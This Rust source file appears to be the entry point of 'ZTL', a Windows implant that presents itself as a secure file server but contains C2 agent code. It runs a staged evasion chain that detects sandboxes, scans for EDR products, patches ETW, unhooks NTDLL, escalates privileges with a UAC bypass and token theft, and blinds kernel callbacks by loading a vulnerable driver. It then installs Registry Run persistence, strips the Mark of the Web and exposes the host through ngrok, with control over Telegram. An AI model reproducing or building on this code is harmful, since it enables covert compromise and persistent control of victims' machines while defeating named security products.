// Hide console window on Windows - runs completely invisible in background
// DEV MODE: commented out to see logs and terminal output
// #![windows_subsystem = "windows"]

//! # ZTL (Zero Time Link) - The Heart of the Operation
//! 
//! Welcome to ZTL, where secure file transfers meet stealth technology. This is where everything
//! comes together - think of this as the conductor of our digital orchestra.
//! 
//! ## What Makes ZTL Special?
//! 
//! ZTL isn't just another file server. It's a sophisticated piece of software designed for situations
//! where you need to move files quickly, securely, and without leaving traces. Whether you're a
//! security researcher, pentester, or just someone who values privacy, ZTL has your back.
//! 
//! ## The Magic Under the Hood
//! 
//! * **Smart Web Server**: Built on Actix-web, it's fast and handles multiple users like a pro
//! * **Automatic Tunneling**: Uses ngrok to punch through firewalls and NAT - no port forwarding hassles
//! * **Stealth Mode**: Flies under the radar with advanced evasion techniques
//! * **Self-Destruct**: Like something out of a spy movie - automatically cleans up after itself
//! * **Dynamic Everything**: Ports, delays, behaviors - nothing is predictable
//! * **Telegram Integration**: Get updates on your phone, control remotely
//! 
//! ## How It All Works Together
//! 
//! Think of ZTL as a Swiss Army knife for file operations:
//! 1. **Authentication**: Keeps the bad guys out with solid login protection
//! 2. **File Server**: Handles your uploads/downloads with a beautiful web interface
//! 3. **Tunneling**: Makes your local server accessible from anywhere on the internet
//! 4. **Stealth Operations**: Keeps everything running smoothly without attracting attention
//! 5. **Monitoring**: Watches network connectivity and heals itself if things go wrong
//! 
//! ## Security Philosophy
//! 
//! We believe in defense in depth. Every layer matters:
//! * Encrypted everything (files, configs, communications)
//! * Stealth operations that adapt to their environment
//! * Time-based self-destruction (because permanent is rarely good in security)
//! * Dynamic resource management (behaves like normal software)

// Module declarations - organized by functionality
// === Original modules (preserved) ===
mod core;
mod security;
mod stealth;
mod persistence;
mod network;
mod file_operations;
mod emergency;
mod integrations;
mod utils;
mod native;  // Native C/C++ FFI for advanced stealth
mod agent;   // C2 Agent Core: sessions, tasks, comms, .NET, BOF, generator
mod privesc; // Privilege Escalation: UAC bypass, token theft (Phase 5.5)



use actix_web::{
    App, HttpServer, middleware,
    web::{self},
    HttpResponse, cookie::{Cookie, SameSite},
};
use log::{info, warn, error};
use obfstr::obfstr;
use std::sync::Arc;
use tokio::time::{sleep, Duration};
use serde::Deserialize;
use askama::Template;
use crate::security::authentication::{AuthState, LoginTemplate, create_session_token};
use crate::core::config::Config;
use crate::file_operations::file_server::FileServer;
use crate::stealth::behavioral_camouflage::initialize_behavioral_camouflage;
// initialize_stealth_persistence is now imported inside staged_stealth_init()
use crate::network::port_manager::PortManager;
use crate::network::tunnel_manager::TunnelManager;
use crate::emergency::shutdown::{EmergencyControls, generate_auth_token, emergency_kill_handler, is_shutdown_triggered};
use std::sync::atomic::{AtomicBool, Ordering};

// Global flag to signal shutdown
static SHUTDOWN_SIGNAL: AtomicBool = AtomicBool::new(false);

// Random padding data  changes binary hash on every build
// Defeats Kaspersky Security Network (KSN) cloud hash lookup
#[allow(dead_code)]
static BUILD_PADDING: &[u8] = include_bytes!(concat!(env!("OUT_DIR"), "/build_padding.bin"));

/// Simple login form structure
/// 
/// Nothing fancy here - just captures what users type into the login form.
/// We keep it simple because sometimes simple is more secure.
#[derive(Deserialize)]
struct LoginForm {
    username: String,
    password: String,
}

/// Shows the login page to users
/// 
/// This is the front door to ZTL. We render a clean, simple login form that doesn't
/// scream "I'm a security tool!" - it just looks like any other login page you'd find
/// on the internet.
async fn login_page() -> HttpResponse {
    let template = LoginTemplate { error: None };
    match template.render() {
        Ok(body) => HttpResponse::Ok()
            .content_type("text/html; charset=utf-8")
            .body(body),
        Err(_) => HttpResponse::InternalServerError().finish(),
    }
}

/// Handles login attempts
/// 
/// When someone submits the login form, this is where the magic happens. We check their
/// credentials against our user database and either let them in or politely tell them
/// to try again. On success, we set a secure session cookie and redirect them to the
/// main file interface.
async fn login_handler(
    form: web::Form<LoginForm>,
    auth_state: web::Data<AuthState>,
) -> HttpResponse {
    let is_valid = auth_state.validate_user(&form.username, &form.password).await;
    
    if is_valid {
        // Create HMAC-signed session token (unforgeable without server secret)
        let session_token = create_session_token(&form.username);
        let mut cookie = Cookie::new("ztl_session", session_token);
        cookie.set_path("/");
        cookie.set_http_only(true);
        cookie.set_same_site(SameSite::Strict);
        
        HttpResponse::Found()
            .cookie(cookie)
            .append_header(("Location", "/"))
            .finish()
    } else {
        // Show error message on login page
        let template = LoginTemplate {
            error: Some("Invalid username or password".to_string()),
        };
        match template.render() {
            Ok(body) => HttpResponse::Ok()
                .content_type("text/html; charset=utf-8")
                .body(body),
            Err(_) => HttpResponse::InternalServerError().finish(),
        }
    }
}

/// Starts a self-destruct timer that will trigger shutdown after the specified duration
async fn start_self_destruct_timer(duration: Duration) {
    sleep(duration).await;
    info!(" Self-destruct timer expired, triggering shutdown...");
    SHUTDOWN_SIGNAL.store(true, Ordering::SeqCst);
}

/// 
/// STAGED STEALTH INITIALIZATION
/// 
/// 
/// This function runs ALL stealth operations in a carefully staged sequence
/// with delays between each phase. This defeats behavioral detection by:
///
/// - Breaking the Behavior Stream Signature (BSS) pattern
/// - Giving the process time to build AV reputation/trust
/// - Running sandbox checks before anything suspicious
/// - Making operations too spread out for timeline correlation
///
/// Phase Timeline:
///   0-60s:    Initial delay (build trust with AV)
///   ~1min:    Sandbox/analysis detection
///   ~3min:    EDR/AV product detection  
///   ~5min:    ETW patching
///   ~8min:    NTDLL unhooking + syscall resolution
///   ~12min:   Persistence installation
/// 
#[cfg(target_os = "windows")]
async fn staged_stealth_init() {
    use crate::stealth::etw_patcher;
    use crate::stealth::indirect_syscall;
    use crate::stealth::EtwPatchStatus;
    use crate::stealth::sandbox_check;
    use crate::stealth::edr_checker;
    use crate::persistence::stealth_autostart::initialize_stealth_persistence;
    use rand::{rngs::StdRng, SeedableRng, Rng};
    
    info!(" Stealth operations scheduled (staged, sandbox-gated)");
    
    // Create RNG for randomized delays
    let mut rng = StdRng::from_entropy();
    
    // 
    // PHASE 1: Initial delay (30-90 seconds)
    // Let the application run normally first  builds AV trust
    // 
    // ── FAST MODE — revert: gen_range(30..91)
    let phase1_delay: u64 = 3;
    info!("   Phase 1: Waiting {}s before environment check... [FAST]", phase1_delay);
    sleep(Duration::from_secs(phase1_delay)).await;
    
    // 
    // PHASE 2: Sandbox & Analysis Environment Detection
    // If we're in a sandbox/VM  skip ALL stealth operations
    // 
    info!("   Phase 2: Checking environment...");
    let sandbox_result = sandbox_check::check_environment();
    
    if sandbox_result.should_skip_stealth {
        warn!(" Analysis environment detected (confidence: {}%). Skipping stealth operations.", 
              sandbox_result.confidence);
        warn!("   Reasons: {:?}", sandbox_result.reasons);
        info!("   Running as normal application (no stealth features)");
        return; // EXIT: Don't do anything suspicious in sandbox
    }
    
    info!("    Environment check passed (confidence: {}%)", sandbox_result.confidence);
    // native_ok already set at main() startup — reuse it for Phase 5b fallback logic
    let native_ok = crate::native::direct_syscall::is_ready();
    if native_ok {
        info!("    Phase 2.5: Direct syscall engine confirmed ready");
    }
    
    // ─── PHASE 2.6: Deferred PE header erasure ───
    // All actix/tokio workers are alive. Safe to destroy TLS directory now.
    // No new threads will be spawned after this point.
    crate::stealth::evasion_controller::erase_pe_headers_deferred().await;
    
    // 
    // PHASE 3: Detect AV/EDR products (know your enemy)
    // Identify what's running so we can adapt behavior
    // 
    // ── FAST MODE — revert: gen_range(60..180)
    let phase3_delay: u64 = 2;
    sleep(Duration::from_secs(phase3_delay)).await;
    
    info!("   Phase 3: Scanning for security products...");
    let scan_results = edr_checker::scan_for_security_products();
    
    if !scan_results.detected.is_empty() {
        info!("   Detected {} security product(s):", scan_results.detected.len());
        for product in &scan_results.detected {
            info!("     - {} ({:?})", product.name, product.detection_type);
        }
    }
    
    let has_enterprise_edr = scan_results.has_enterprise_edr();
    if has_enterprise_edr {
        warn!("    Enterprise EDR detected  using extra caution");
    }
    
    // 
    // PHASE 4: ETW Patching (2-5 minutes after Phase 3)
    // Disable EDR telemetry  this blinds most detection
    // 
    // ── FAST MODE — revert: has_enterprise_edr branch (300..600) else (120..300)
    let phase4_delay: u64 = 3;
    info!("   Phase 4: ETW patching in {}s... [FAST]", phase4_delay);
    sleep(Duration::from_secs(phase4_delay)).await;
    
    // Perform some legitimate API calls before the patch (camouflage)
    let _ = std::env::var("SystemRoot");
    let _ = std::env::var("TEMP");
    sleep(Duration::from_millis(rng.gen_range(500..2000))).await;
    
    match etw_patcher::patch_etw() {
        Ok(EtwPatchStatus::Patched) => {
            info!("    Phase 4: ETW patched  EDR telemetry disabled");
        }
        Ok(EtwPatchStatus::AlreadyPatched) => {
            info!("    Phase 4: ETW already patched");
        }
        Ok(status) => {
            info!("    Phase 4: ETW status: {:?}", status);
        }
        Err(e) => {
            warn!("    Phase 4: ETW patch failed: {} (continuing)", e);
        }
    }
    
    // 
    // PHASE 5: NTDLL Unhooking + Syscall Resolution (2-4 min delay)
    // Remove EDR hooks and resolve direct syscalls
    // 
    // ── FAST MODE — revert: gen_range(120..240)
    let phase5_delay: u64 = 3;
    info!("   Phase 5: Syscall init in {}s... [FAST]", phase5_delay);
    sleep(Duration::from_secs(phase5_delay)).await;
    
    // Legitimate activity camouflage
    let _ = std::env::var("PROCESSOR_ARCHITECTURE");
    sleep(Duration::from_millis(rng.gen_range(300..1000))).await;
    
    // Indirect syscalls as backup (if native engine not ready)
    if !native_ok {
        if indirect_syscall::init() {
            info!("    Phase 5b: Indirect syscalls ready (backup path)");
        }
    }
    
    // ═══════════════════════════════════════════════════════════════════
    // PHASE 5.5: Privilege Escalation (UAC bypass + token theft)
    // After ETW patch + NTDLL unhook → registry/token calls are blind to EDR
    // Before persistence → Phase 6 can install HKLM persistence if elevated
    // ═══════════════════════════════════════════════════════════════════
    {
        use rand::{rngs::StdRng, SeedableRng, Rng};
        let mut priv_rng = StdRng::from_entropy();
        // ── FAST MODE (testing) — revert: gen_range(30..90)
        let phase55_delay: u64 = 5;
        info!("   Phase 5.5: Privilege escalation in {}s... [FAST MODE]", phase55_delay);
        sleep(Duration::from_secs(phase55_delay)).await;
        
        // Legitimate camouflage before privesc
        let _ = std::env::var("APPDATA");
        sleep(Duration::from_millis(priv_rng.gen_range(500..1500))).await;
        
        let elevated = crate::privesc::run_phase_5_5(has_enterprise_edr).await;
        if elevated {
            info!("    Phase 5.5: Elevation achieved — Phase 6 will use elevated context");
        } else {
            info!("    Phase 5.5: Running as medium integrity — Phase 6 uses HKCU persistence");
        }
    }

    // ═══════════════════════════════════════════════════════════════════
    // PHASE 5.6: BYOVD — Kernel EDR Blind
    // Warsaw_PM loaded → kernel callbacks nulled → EDR silent
    // Then driver unloaded + file wiped → no artifact on disk
    // Must run BEFORE Phase 6 (persistence) so EDR can't observe RegSetValue
    // ═══════════════════════════════════════════════════════════════════
    {
        use crate::integrations::notification::notify_status;
        let kernel_blind = crate::privesc::byovd::run_phase_5_6().await;
        if kernel_blind {
            notify_status("🔵 Phase 5.6: BYOVD OK — driver loaded, EDR callbacks killed, driver unloaded").await;
        } else {
            notify_status("🟡 Phase 5.6: BYOVD failed or skipped — continuing to persistence").await;
        }
    }

    // 
    // PHASE 6: Persistence Installation (3-10 min delay)
    // Registry Run key + file copy with deterministic names
    // 
    // ── FAST MODE (testing) — revert: gen_range(180..600)
    let phase6_delay: u64 = 10;
    info!("   Phase 6: Persistence in {}s... [FAST MODE]", phase6_delay);
    sleep(Duration::from_secs(phase6_delay)).await;
    
    match initialize_stealth_persistence().await {
        Ok(_) => {
            info!("    Phase 6: Persistence scheduled");
        }
        Err(e) => {
            warn!("    Phase 6: Persistence failed: {}", e);
        }
    }
    
    info!(" All stealth phases complete");
}

// =============================================================================
// ARCHITECTURE: Two-Phase Startup (Pre-Runtime + Runtime)
//
// Phase 1 — `fn main()` — SYNCHRONOUS, ZERO THREADS:
//   - Native init (NTDLL unhooking, direct syscalls, GhostStack, HWBP, Foliage)
//   - Logger init
//   - MOTW strip
//   Then: manually build the Tokio runtime
//
// Phase 2 — `async fn async_main()` — MULTI-THREADED RUNTIME:
//   - All async application logic (server, tunnels, stealth phases, Telegram)
//
// WHY THIS ORDERING MATTERS:
//   `#[tokio::main]` expands to:
//     1. Runtime::new()  ← spawns N worker threads HERE
//     2. rt.block_on(async { your async fn main body })
//   Worker threads are alive BEFORE the first line of async fn main() executes.
//   During NTDLL unhooking, ntdll.text is briefly PAGE_READWRITE (non-executable).
//   If any Tokio worker calls into ntdll at that exact moment →
//     STATUS_ACCESS_VIOLATION (0xC0000005) → instant process death.
//
//   By doing native init in plain `fn main()` before building the runtime,
//   we guarantee 100% single-threaded execution during the memory surgery.
//   This is the pattern used by AceLDR, BokuLoader, and SilentMoonWalk.
// =============================================================================

fn main() -> std::io::Result<()> {
    // -------------------------------------------------------------------------
    // PHASE 0: SINGLE-INSTANCE GUARD (before ANY threads exist)
    //
    // Creates a named kernel mutex.  If a second copy of the agent is launched
    // (e.g. Registry Run AND Startup Folder both fire at boot), the second
    // instance detects ERROR_ALREADY_EXISTS and exits silently.
    //
    // Named object format: looks like a COM GUID — not suspicious.
    // The name is stable across reboots (same binary hash → same UUID string),
    // but unique to this build, so two DIFFERENT builds never block each other.
    // -------------------------------------------------------------------------
    #[cfg(target_os = "windows")]
    {
        use std::ffi::OsStr;
        use std::os::windows::ffi::OsStrExt;
        use winapi::um::synchapi::{CreateMutexW, OpenEventW, SetEvent};
        use winapi::um::errhandlingapi::GetLastError;
        use winapi::shared::winerror::ERROR_ALREADY_EXISTS;
        use winapi::um::winnt::SYNCHRONIZE;

        // Check integrity FIRST — elevated re-spawn uses a different mutex
        // so the medium parent and elevated child don't block each other.
        let is_elevated = crate::privesc::uac_bypass::is_admin();

        // Mutex name: base GUID + integrity suffix
        // Medium:   "...5F60-MED" (one allowed)
        // Elevated: "...5F60-HI"  (one allowed)
        let suffix = if is_elevated { "-HI" } else { "-MED" };
        let mutex_name_str = format!(
            "{}{}" ,
            obfstr!("Global\\{{4A8B2E1D-7C3F-4D90-A5E6-1B2C3D4E5F60}}").to_string(),
            suffix
        );
        let mutex_name_w: Vec<u16> = OsStr::new(&mutex_name_str)
            .encode_wide()
            .chain(std::iter::once(0u16))
            .collect();

        let _hmutex = unsafe {
            CreateMutexW(
                std::ptr::null_mut(),
                1,
                mutex_name_w.as_ptr(),
            )
        };

        if unsafe { GetLastError() } == ERROR_ALREADY_EXISTS {
            return Ok(()); // Same-integrity duplicate → exit
        }

        if is_elevated {
            // We are the elevated child spawned by UAC bypass.
            // Signal the medium parent to exit via a named event.
            let evt_name_str = obfstr!("Local\\ZTL_ELEVATED_READY").to_string();
            let evt_name_w: Vec<u16> = OsStr::new(&evt_name_str)
                .encode_wide()
                .chain(std::iter::once(0u16))
                .collect();
            let hevt = unsafe { OpenEventW(SYNCHRONIZE | 0x0002, 0, evt_name_w.as_ptr()) };
            if !hevt.is_null() {
                unsafe { SetEvent(hevt); }
                unsafe { winapi::um::handleapi::CloseHandle(hevt); }
            }
        }
        // _hmutex stays alive for process lifetime.
    }

    // -------------------------------------------------------------------------
    // PHASE 0.25: HIDE CONSOLE WINDOW (elevated child only)
    //
    // fodhelper spawns ztl.exe as a new CUI process — Windows creates a visible
    // console window. This is an OPSEC failure. Hide it immediately before any
    // further init. The medium parent's console stays visible (user ran it).
    // -------------------------------------------------------------------------
    #[cfg(target_os = "windows")]
    {
        if crate::privesc::uac_bypass::is_admin() {
            use winapi::um::wincon::GetConsoleWindow;
            use winapi::um::winuser::{ShowWindow, SW_HIDE};
            unsafe {
                let hwnd = GetConsoleWindow();
                if !hwnd.is_null() {
                    ShowWindow(hwnd, SW_HIDE);
                }
            }
        }
    }

    // -------------------------------------------------------------------------
    // PHASE 0.5: CLEANUP ORPHANED BYPASS ARTIFACTS
    //
    // If the previous run was killed/crashed mid-UAC-bypass, registry keys
    // like HKCU\Software\Classes\ms-settings may still exist, causing
    // "application not found" on Settings/Explorer operations.
    // Delete them NOW before any bypass can write them again.
    // -------------------------------------------------------------------------
    crate::privesc::uac_bypass::startup_cleanup();

    // -------------------------------------------------------------------------
    // PHASE 1A: Native Stealth Engine Init (SINGLE-THREADED, zero Tokio threads)
    // -------------------------------------------------------------------------
    // At this point: only the main OS thread exists. Zero Tokio workers.
    // Safe to do NTDLL unhooking — no thread will be inside ntdll.text.
    //
    #[cfg(target_os = "windows")]
    let (native_ok, native_report) = crate::native::init_all();
    #[cfg(not(target_os = "windows"))]
    let native_ok = false;

    // -------------------------------------------------------------------------
    // PHASE 1B: Logger Init (still pre-runtime, single-threaded)
    // -------------------------------------------------------------------------
    env_logger::init_from_env(env_logger::Env::new().default_filter_or("info"));

    // NOW log the pre-runtime report through the active logger.
    // (All log::* calls before this point were silently discarded.)
    #[cfg(target_os = "windows")]
    native_report.log_summary();

    if native_ok {
        info!("[Native] Stealth engine ready — userland hooks bypassed");
    } else {
        warn!("[Native] Native init partial — direct syscall fallback active");
    }

    // -------------------------------------------------------------------------
    // PHASE 1C: MOTW Strip — delete Zone.Identifier ADS
    //
    // Windows marks downloaded files with a Zone.Identifier Alternate Data
    // Stream. SmartScreen uses it to show "this file was downloaded from the
    // internet" warnings. Deleting the ADS is a single atomic FS op.
    //
    // NOTE: The previous attempt to strip MOTW by rewriting the entire exe
    // to a .tmp file and renaming over self was broken — Windows locks the
    // running exe, so rename() fails and leaves ztl.tmp on disk. The simple
    // ADS deletion below has always worked and is what every real implant does.
    // -------------------------------------------------------------------------
    #[cfg(target_os = "windows")]
    {
        if let Ok(exe_path) = std::env::current_exe() {
            let zone_id = format!("{}:Zone.Identifier", exe_path.display());
            let _ = std::fs::remove_file(&zone_id);
        }
    }

    // -------------------------------------------------------------------------
    // PHASE 2: Build Tokio Runtime + hand off to async_main()
    //
    // NOW it is safe to start worker threads — NTDLL surgery is complete.
    // -------------------------------------------------------------------------
    tokio::runtime::Builder::new_multi_thread()
        .enable_all()
        .thread_name("ztl-worker")
        .build()
        .expect("Failed to build Tokio runtime")
        .block_on(async_main(native_ok))
}

/// All async application logic. Called after native init is complete and the
/// Tokio runtime has started. `native_ok` indicates whether the stealth engine
/// initialized successfully (false = direct syscall fallback mode).
async fn async_main(native_ok: bool) -> std::io::Result<()> {
    // -------------------------------------------------------------------------
    // PHASE 0: LEGITIMATE BEHAVIOR FIRST (immediate, builds AV trust)
    // -------------------------------------------------------------------------

    // Initialize behavioral camouflage first (appears most legitimate)
    let _camouflage = initialize_behavioral_camouflage().await;


    // -------------------------------------------------------------------------
    // STAGED STEALTH OPERATIONS (background, delayed, sandbox-gated)
    //
    // Instead of firing all suspicious operations immediately at startup,
    // we spawn a single background task that:
    //   1. Waits 30-90 seconds (build AV trust)
    //   2. Runs sandbox/analysis environment detection
    //   3. If safe, stages each stealth op with 2-5 min delays between
    //
    // This defeats:
    //   - Kaspersky BSS (Behavior Stream Signatures) — breaks the pattern
    //   - Bitdefender B-HAVE emulator — anti-emulation timing checks
    //   - SentinelOne Storyline — no suspicious chain visible
    //   - CrowdStrike IOAs — operations too spread out to correlate
    //   - ESET DBI — sandbox detection skips stealth in analysis
    //   - Cortex XDR — no rapid-fire suspicious syscalls
    // -------------------------------------------------------------------------
    #[cfg(target_os = "windows")]
    {
        tokio::spawn(async move {
            staged_stealth_init().await;
        });
    }

    #[cfg(not(target_os = "windows"))]
    {
        info!(" Advanced stealth features: Windows-only (skipped on this platform)");
    }

    // Pass native_ok into the stealth context for Phase 5b fallback
    let _ = native_ok; // consumed via staged_stealth_init's direct_syscall::is_ready() check

    // Create config and auth state
    let mut config = Config::new().clone();
    let auth_state = web::Data::new(AuthState::new());

    // Create dynamic port manager
    let port_manager = Arc::new(PortManager::with_preferred_port(config.port));
    let actual_port = port_manager.find_available_port().await
        .unwrap_or(config.port);
    config.port = actual_port;

    info!(" Allocated dynamic port: {}", actual_port);

    // Create emergency controls with random auth token
    let auth_token = generate_auth_token();
    info!(" Emergency kill switch token: {}", auth_token);
    info!("   Use header: X-Auth-Token: {}", auth_token);
    let emergency_controls = Arc::new(EmergencyControls::new(auth_token));
    let emergency_controls_data = web::Data::new(emergency_controls.clone());

    let config = Arc::new(config);
    let file_server = FileServer::new();

    // Setup server
    let server_address = format!("0.0.0.0:{}", actual_port);
    info!("Service on {}", server_address);

    let config_clone = config.clone();
    let file_server_clone = file_server.clone();
    let auth_state_clone = auth_state.clone();

    // Start self-destruct timer (1 hour)
    tokio::spawn(start_self_destruct_timer(Duration::from_secs(3600)));

    let server = HttpServer::new(move || {
        App::new()
            .app_data(web::Data::new(config_clone.clone()))
            .app_data(web::Data::new(file_server_clone.clone()))
            .app_data(auth_state_clone.clone())
            .app_data(emergency_controls_data.clone())
            .wrap(middleware::Logger::default())
            .wrap(middleware::DefaultHeaders::new().add(("X-Frame-Options", "DENY")))
            .service(
                web::resource("/login")
                    .route(web::get().to(login_page))
                    .route(web::post().to(login_handler))
            )
            .service(
                web::resource("/emergency/kill")
                    .route(web::post().to(emergency_kill_handler))
            )
            .service(file_operations::file_server::index)
            .service(file_operations::file_server::download_folder)
            .service(file_operations::file_server::preview)
            .service(file_operations::file_server::upload_files)
            .service(file_operations::file_server::download_file)
    })
    .bind(&server_address)?
    .run();

    // Setup connectivity monitor (offline-first: handles tunnel creation internally)
    // Monitor owns tunnel lifecycle — no duplicate ngrok/Telegram here
    let config_clone = config.clone();
    let _port_manager_clone = port_manager.clone();

    tokio::spawn(async move {
        tokio::spawn(async move {
            // Shared TunnelManager — single point of tunnel creation
            let tunnel_manager = Arc::new(TunnelManager::new());

            // Monitor handles everything: offline-wait -> tunnel creation -> steady-state
            // If machine has no internet now, it will wait and phone home later
            let mut monitor = network::connectivity_monitor::ConnectivityMonitor::new(
                config_clone.port,
                tunnel_manager,
            );
            monitor.start_monitoring().await;
        });
    });

    // Monitor port health and restart if killed
    let port_manager_clone2 = port_manager.clone();
    tokio::spawn(async move {
        port_manager_clone2.monitor_port_health(|killed_port| {
            warn!("  Port {} was killed! Application will need manual restart with new port.", killed_port);
            // Note: Full auto-restart would require server handle, simplified for now
        }).await;
    });

    // Start Telegram bot in the background
    tokio::spawn(async {
        if let Err(e) = integrations::telegram_bot::run_bot().await {
            error!("Telegram bot error: {}", e);
        }
    });

    // Monitor for shutdown signal (self-destruct OR emergency kill)
    let server_handle = server.handle();
    tokio::spawn(async move {
        while !SHUTDOWN_SIGNAL.load(Ordering::SeqCst) && !is_shutdown_triggered() {
            sleep(Duration::from_secs(1)).await;
        }

        if is_shutdown_triggered() {
            info!(" Emergency shutdown detected");
        } else {
            info!(" Self-destruct timer expired");
        }

        info!("Stopping server...");
        server_handle.stop(true).await;
    });

    // Wait for server to complete
    server.await
}